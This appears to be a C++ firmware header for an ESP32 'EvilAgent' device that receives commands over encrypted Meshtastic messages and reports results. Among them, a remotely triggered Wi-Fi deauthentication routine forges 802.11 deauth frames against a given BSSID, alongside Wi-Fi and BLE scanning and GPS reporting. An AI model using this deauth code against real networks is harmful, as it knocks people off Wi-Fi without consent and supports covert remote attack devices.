#pragma once
// EvilAgent firmware: a headless remote-command receiver over NightSignal/Meshtastic DMs.
// Boots to a status screen, listens for !RC| commands, executes them, sends !RR| results.
// No Evil module registry, kernel, or tool UIs. Uses Evil's core (display, input, storage, board,
// theme) and the NightSignal mesh layer (meshservice, meshnode, meshradio) directly.
#ifdef EVIL_AGENT

#include "../../../core/board.h"
#include "../../../core/display.h"
#include "../../../core/input.h"
#include "../../../core/kernel.h"
#include "../../../core/storage.h"
#include "../../../core/theme.h"
#include "../meshtastic/meshnode.h"
#include "../meshtastic/meshradio.h"
#include "../meshtastic/meshservice.h"
#include "remote_proto.h"

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_system.h>
#include <esp_heap_caps.h>
#ifndef EVIL_BLE_DISABLED
#include <BLEDevice.h>
#include <BLEScan.h>
#include <BLEAdvertisedDevice.h>
#endif

namespace evil {
namespace agent {

static const char* const LOG_PATH = "/evil/remote/log.txt";
static const char* const LOG_OLD  = "/evil/remote/log_old.txt";
static const uint32_t LOG_MAX = 64 * 1024;

static constexpr Color rgb(uint32_t c) { return (Color)((c >> 8 & 0xf800) | (c >> 5 & 0x07e0) | (c >> 3 & 0x001f)); }
static const Color BG  = rgb(0x0d1117), DIM = rgb(0x8b949e), WHT = rgb(0xffffff);
static const Color GR  = rgb(0x7ee787), RD = rgb(0xff5555), YE = rgb(0xffd479);
static const Color CY  = rgb(0x8be9fd), TITLE = rgb(0x67ea94);

enum Page { STATUS, HELP, LOG_VIEW };
static Page page = STATUS;
static bool busy = false;
static uint32_t lastRefresh = 0, notifyUntil = 0;
static char notifyLine[64] = "";
static char lastCmd[80] = "none yet";
static int logScroll = 0;

static void logToSd(uint32_t from, const char* cmd, const char* result) {
  if (!storage().sdOk()) return;
  storage().mkdirs("/evil/remote");
  fs::File f = storage().open(LOG_PATH, "a", true);
  if (!f) return;
  if (f.size() > LOG_MAX) {
    f.close();
    storage().remove(LOG_OLD);
    storage().rename(LOG_PATH, LOG_OLD);
    f = storage().open(LOG_PATH, "a", true);
    if (!f) return;
  }
  uint32_t now = millis();
  uint32_t u = meshnode::unixNow();
  if (u)
    f.printf("[%02lu:%02lu:%02lu] from=!%08lx cmd=%s result=%s\n",
            (unsigned long)(u / 3600 % 24), (unsigned long)(u / 60 % 60), (unsigned long)(u % 60),
            (unsigned long)from, cmd, result);
  else
    f.printf("[%lums] from=!%08lx cmd=%s result=%s\n",
            (unsigned long)now, (unsigned long)from, cmd, result);
  f.close();
}

static void sendResult(uint32_t to, const char* rsp) {
  const char* why = "";
  meshnode::sendText(rsp, to, 0, 0, false, &why);
}

static void sendMultiResult(uint32_t to, const char* cmd, const char* data) {
  rc::ResultParts parts;
  rc::splitResult(cmd, data, &parts);
  for (int i = 0; i < parts.count; i++) {
    sendResult(to, parts.parts[i]);
    if (i < parts.count - 1) delay(100);
  }
}

static void execWifiScan(uint32_t from) {
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_SCAN", "STARTED"); sendResult(from, rsp); }
  WiFi.mode(WIFI_STA);
  int found = WiFi.scanNetworks(false, true, false, 300);
  char buf[1024] = "";
  int off = 0;
  for (int i = 0; i < found && off < (int)sizeof(buf) - 60; i++) {
    off += snprintf(buf + off, sizeof(buf) - (size_t)off, "%s,%d,ch%d,%s;",
                    WiFi.SSID(i).c_str(), WiFi.RSSI(i), WiFi.channel(i),
                    WiFi.encryptionType(i) == WIFI_AUTH_OPEN ? "open" : "sec");
  }
  char header[32]; snprintf(header, sizeof(header), "DONE|%d|", found);
  char data[1200]; snprintf(data, sizeof(data), "%s%s", header, buf);
  sendMultiResult(from, "WIFI_SCAN", data);
  WiFi.scanDelete();
  WiFi.mode(WIFI_OFF);
}

static void execWifiDeauth(uint32_t from, const char* bssidStr) {
  uint8_t bssid[6];
  if (sscanf(bssidStr, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
             &bssid[0], &bssid[1], &bssid[2], &bssid[3], &bssid[4], &bssid[5]) != 6) {
    char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_DEAUTH", "FAIL|bad BSSID");
    sendResult(from, rsp); return;
  }
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_DEAUTH", "STARTED"); sendResult(from, rsp); }
  WiFi.mode(WIFI_STA);
  esp_wifi_start();
  esp_wifi_set_promiscuous(true);
  uint8_t pkt[26] = {0xC0, 0x00, 0x3A, 0x01};
  memcpy(pkt + 4, bssid, 6);   // DA = BSSID (broadcast deauth)
  memcpy(pkt + 10, bssid, 6);  // SA = BSSID
  memcpy(pkt + 16, bssid, 6);  // BSSID
  pkt[24] = 0x07; pkt[25] = 0x00;  // reason: class 3 frame
  int sent = 0;
  for (int i = 0; i < 50; i++) {
    if (esp_wifi_80211_tx(WIFI_IF_STA, pkt, sizeof(pkt), false) == ESP_OK) sent++;
    delay(2);
  }
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
  char data[64]; snprintf(data, sizeof(data), "DONE|sent=%d", sent);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_DEAUTH", data);
  sendResult(from, rsp);
}

static void execWifiStatus(uint32_t from) {
  const char* st = "idle";
  if (WiFi.status() == WL_CONNECTED) st = "connected";
  else if (WiFi.getMode() != WIFI_OFF) st = "on";
  char data[128]; snprintf(data, sizeof(data), "%s|IP=%s|RSSI=%d",
                           st, WiFi.localIP().toString().c_str(), WiFi.RSSI());
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WIFI_STATUS", data);
  sendResult(from, rsp);
}

static void execBleScan(uint32_t from) {
#ifndef EVIL_BLE_DISABLED
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_SCAN", "STARTED"); sendResult(from, rsp); }
  BLEDevice::init("");
  BLEScan* scan = BLEDevice::getScan();
  scan->setActiveScan(true);
  BLEScanResults* results = scan->start(5, false);
  char buf[1024] = "";
  int off = 0, cnt = results ? results->getCount() : 0;
  for (int i = 0; i < cnt && off < (int)sizeof(buf) - 80; i++) {
    BLEAdvertisedDevice d = results->getDevice(i);
    off += snprintf(buf + off, sizeof(buf) - (size_t)off, "%s,%s,%d;",
                    d.getName().c_str(), d.getAddress().toString().c_str(), d.getRSSI());
  }
  BLEDevice::deinit(true);
  char header[32]; snprintf(header, sizeof(header), "DONE|%d|", cnt);
  char data[1200]; snprintf(data, sizeof(data), "%s%s", header, buf);
  sendMultiResult(from, "BLE_SCAN", data);
#else
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_SCAN", "FAIL|BLE disabled");
  sendResult(from, rsp);
#endif
}

static void execBleStatus(uint32_t from) {
#ifndef EVIL_BLE_DISABLED
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_STATUS", "available");
#else
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_STATUS", "disabled");
#endif
  sendResult(from, rsp);
}

static void execStatus(uint32_t from) {
  int batt = boardBattery();
  uint32_t heap = ESP.getFreeHeap();
  uint32_t up = millis() / 1000;
  char gps[48] = "no fix";
  if (meshnode::mesh()) {
    MtMesh* m = meshnode::mesh();
    if (m->hasFix) snprintf(gps, sizeof(gps), "%.6f,%.6f", m->fixLatI * 1e-7, m->fixLonI * 1e-7);
  }
  char data[200];
  snprintf(data, sizeof(data), "batt=%d%%|heap=%luK|up=%lus|gps=%s|fw=EvilAgent 1.5",
           batt, (unsigned long)(heap / 1024), (unsigned long)up, gps);
  // log GPS as "fix" or "no fix" only (privacy)
  char logGps[16]; snprintf(logGps, sizeof(logGps), "%s", strncmp(gps, "no fix", 6) == 0 ? "no fix" : "fix");
  (void)logGps;
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "STATUS", data);
  sendResult(from, rsp);
}

static void execPing(uint32_t from) {
  uint32_t up = millis() / 1000;
  char data[64]; snprintf(data, sizeof(data), "PONG|uptime=%lus", (unsigned long)up);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "PING", data);
  sendResult(from, rsp);
}

static void execRestart(uint32_t from) {
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "RESTART", "OK");
  sendResult(from, rsp);
  delay(500);
  ESP.restart();
}

static void handleCommand(uint32_t from, const rc::Parsed& p) {
  snprintf(notifyLine, sizeof(notifyLine), "Remote: %s from !%04lx",
           p.cmd < rc::CMD_COUNT ? rc::kCmds[p.cmd].name : "?", (unsigned long)(from & 0xFFFF));
  notifyUntil = millis() + 2000;

  const char* cmdName = p.cmd < rc::CMD_COUNT ? rc::kCmds[p.cmd].name : "?";
  const char* result = "OK";

  switch (p.cmd) {
    case rc::CMD_WIFI_SCAN:   execWifiScan(from); break;
    case rc::CMD_WIFI_DEAUTH: execWifiDeauth(from, p.param); break;
    case rc::CMD_WIFI_STATUS: execWifiStatus(from); break;
    case rc::CMD_BLE_SCAN:    execBleScan(from); break;
    case rc::CMD_BLE_STATUS:  execBleStatus(from); break;
    case rc::CMD_STATUS:      execStatus(from); break;
    case rc::CMD_RESTART:     execRestart(from); break;
    case rc::CMD_PING:        execPing(from); break;
    default: {
      char rsp[rc::MAX_PAYLOAD];
      rc::formatUnknown(rsp, sizeof(rsp), p.param[0] ? p.param : "empty");
      sendResult(from, rsp);
      result = "UNKNOWN";
    } break;
  }

  snprintf(lastCmd, sizeof(lastCmd), "%s from !%04lx -> %s",
           cmdName, (unsigned long)(from & 0xFFFF), result);
  logToSd(from, cmdName, result);
}

static int lastChatIdx = 0;

static void checkIncoming() {
  MtMesh* m = meshnode::mesh();
  if (!m) return;

  while (lastChatIdx < m->nChat) {
    MtChat* c = &m->chat[lastChatIdx];
    lastChatIdx++;
    if (!rc::isCommand(c->text)) continue;
    // security: only accept encrypted DMs (pki flag set, not broadcast)
    if (!c->pki || c->to == 0xFFFFFFFF) continue;
    if (busy) {
      char rsp[rc::MAX_PAYLOAD];
      rc::formatBusy(rsp, sizeof(rsp));
      sendResult(c->from, rsp);
      logToSd(c->from, c->text + rc::PREFIX_LEN, "BUSY");
      continue;
    }
    rc::Parsed p;
    if (!rc::parseCommand(c->text, &p)) continue;
    busy = true;
    handleCommand(c->from, p);
    busy = false;
  }
}

// ---- display ----
static void drawStatus(Display& d) {
  d.clear(BG);
  d.setText(TITLE, BG, 1.2f);
  d.text(6, 2, "EvilAgent 1.5");

  int y = 20;
  auto line = [&](Color fg, const char* label, const char* val) {
    d.setText(DIM, BG, 1.0f); d.text(6, y, label);
    d.setText(fg, BG, 1.0f);  d.text(6 + 6 * ((int)strlen(label) + 1), y, val);
    y += 12;
  };

  char buf[48];
  bool running = meshservice::running();
  line(running ? GR : RD, "Mesh:", running ? "listening" : "starting...");
  if (meshnode::mesh()) {
    MtMesh* m = meshnode::mesh();
    snprintf(buf, sizeof(buf), "%d nodes", m->nNodes);
    line(WHT, "Nodes:", buf);
  }
  int batt = boardBattery();
  snprintf(buf, sizeof(buf), "%d%%", batt < 0 ? 0 : batt);
  line(batt < 20 ? RD : GR, "Batt:", buf);
  uint32_t up = millis() / 1000;
  snprintf(buf, sizeof(buf), "%lu:%02lu:%02lu", (unsigned long)(up / 3600), (unsigned long)(up / 60 % 60), (unsigned long)(up % 60));
  line(WHT, "Up:", buf);
  snprintf(buf, sizeof(buf), "%luK", (unsigned long)(ESP.getFreeHeap() / 1024));
  line(WHT, "Heap:", buf);
  line(CY, "Last:", lastCmd);

  if (millis() < notifyUntil) {
    d.setText(YE, BG, 1.0f);
    d.text(6, d.height() - 24, notifyLine);
  }
  d.setText(DIM, BG, 1.0f);
  d.text(6, d.height() - 12, "h=help  l=log");
  d.flush();
}

static void drawHelp(Display& d) {
  d.clear(BG);
  d.setText(TITLE, BG, 1.0f);
  d.text(6, 2, "EvilAgent - Remote Command Receiver");
  int y = 16;
  auto line = [&](Color fg, const char* s) { d.setText(fg, BG, 1.0f); d.text(6, y, s); y += 10; };
  line(WHT, "Listens for commands over encrypted");
  line(WHT, "Meshtastic DMs and executes them.");
  line(DIM, "");
  line(GR, "Commands accepted:");
  for (int i = 0; i < rc::CMD_COUNT; i++) {
    char l[48]; snprintf(l, sizeof(l), " %s", rc::kCmds[i].name);
    line(CY, l);
    if (y > d.height() - 30) break;
  }
  if (y <= d.height() - 30) {
    line(DIM, "");
    line(DIM, "Log: /evil/remote/log.txt");
    line(DIM, "Test: send PING from Commander");
    line(RD, "Cannot send commands to others.");
  }
  d.setText(DIM, BG, 1.0f);
  d.text(6, d.height() - 12, "Press any key to return");
  d.flush();
}

static void drawLog(Display& d) {
  d.clear(BG);
  d.setText(TITLE, BG, 1.0f);
  d.text(6, 2, "Command Log");
  if (!storage().sdOk()) {
    d.setText(RD, BG, 1.0f); d.text(6, 20, "No SD card"); d.flush(); return;
  }
  fs::File f = storage().open(LOG_PATH, "r");
  if (!f) { d.setText(DIM, BG, 1.0f); d.text(6, 20, "No log yet"); d.flush(); return; }
  // read last ~20 lines
  char lines[20][48];
  int nLines = 0;
  while (f.available() && nLines < 20) {
    String l = f.readStringUntil('\n');
    l.trim();
    if (l.length() > 0) {
      snprintf(lines[nLines % 20], 48, "%s", l.c_str());
      nLines++;
    }
  }
  f.close();
  int start = nLines > 20 ? nLines - 20 : 0;
  int y = 16;
  d.setText(DIM, BG, 1.0f);
  for (int i = start; i < nLines && y < d.height() - 14; i++) {
    d.text(6, y, lines[i % 20]);
    y += 10;
  }
  d.setText(DIM, BG, 1.0f);
  d.text(6, d.height() - 12, "Press any key to return");
  d.flush();
}

// ---- entry points ----
static void begin() {
  boardBegin();
  bool sd = storage().begin();
  // load config
  if (sd) {
    String cfg;
    if (storage().readText("/evil/config/config.txt", cfg)) {
      int start = 0, n = (int)cfg.length();
      while (start < n) {
        int nl = cfg.indexOf('\n', start);
        if (nl < 0) nl = n;
        String line = cfg.substring(start, nl); start = nl + 1;
        line.trim();
        int eq = line.indexOf('=');
        if (eq <= 0 || line.startsWith("#")) continue;
        String key = line.substring(0, eq); key.trim();
        String val = line.substring(eq + 1);
        storage().cfgLoad(key.c_str(), val);
      }
    }
  }
  int br = storage().cfgInt("brightness", 89);
  boardSetBrightness((br < 0 ? 89 : br) * 100 / 255);
  loadTheme(storage().cfgStr("selectedTheme", "/evil/theme.ini").c_str());

  Display& d = *board().display;
  d.clear(BG);
  d.setText(TITLE, BG, 1.5f);
  d.text(6, 30, "EvilAgent 1.5");
  d.setText(DIM, BG, 1.0f);
  d.text(6, 60, "Starting mesh...");
  d.flush();

  meshservice::begin();
  d.setAutoBuffer(true);
  d.setTransientBuffer(true);

  // wait for mesh to come up (up to 15s)
  for (int i = 0; i < 1500 && !meshservice::running(); i++) {
    meshservice::pump();
    delay(10);
  }
  if (meshnode::mesh()) lastChatIdx = meshnode::mesh()->nChat;

  drawStatus(d);
  Serial.printf("[EvilAgent] boot ok heap=%uK mesh=%d\n",
                (unsigned)(ESP.getFreeHeap() / 1024), meshservice::running() ? 1 : 0);
}

static void loop() {
  meshservice::pump();

  board().input->update();
  char key = board().input->nextChar();
  Nav nav = board().input->next();

  if (page == STATUS) {
    checkIncoming();
    if (key == 'h' || key == 'H') { page = HELP; drawHelp(*board().display); return; }
    if (key == 'l' || key == 'L') { page = LOG_VIEW; drawLog(*board().display); return; }
    if (millis() - lastRefresh >= 2500 || millis() < notifyUntil) {
      drawStatus(*board().display);
      lastRefresh = millis();
    }
  } else if (page == HELP) {
    if (key || nav != Nav::NONE) { page = STATUS; lastRefresh = 0; }
  } else if (page == LOG_VIEW) {
    if (key || nav != Nav::NONE) { page = STATUS; lastRefresh = 0; }
  }
}

}  // namespace agent
}  // namespace evil
#endif  // EVIL_AGENT
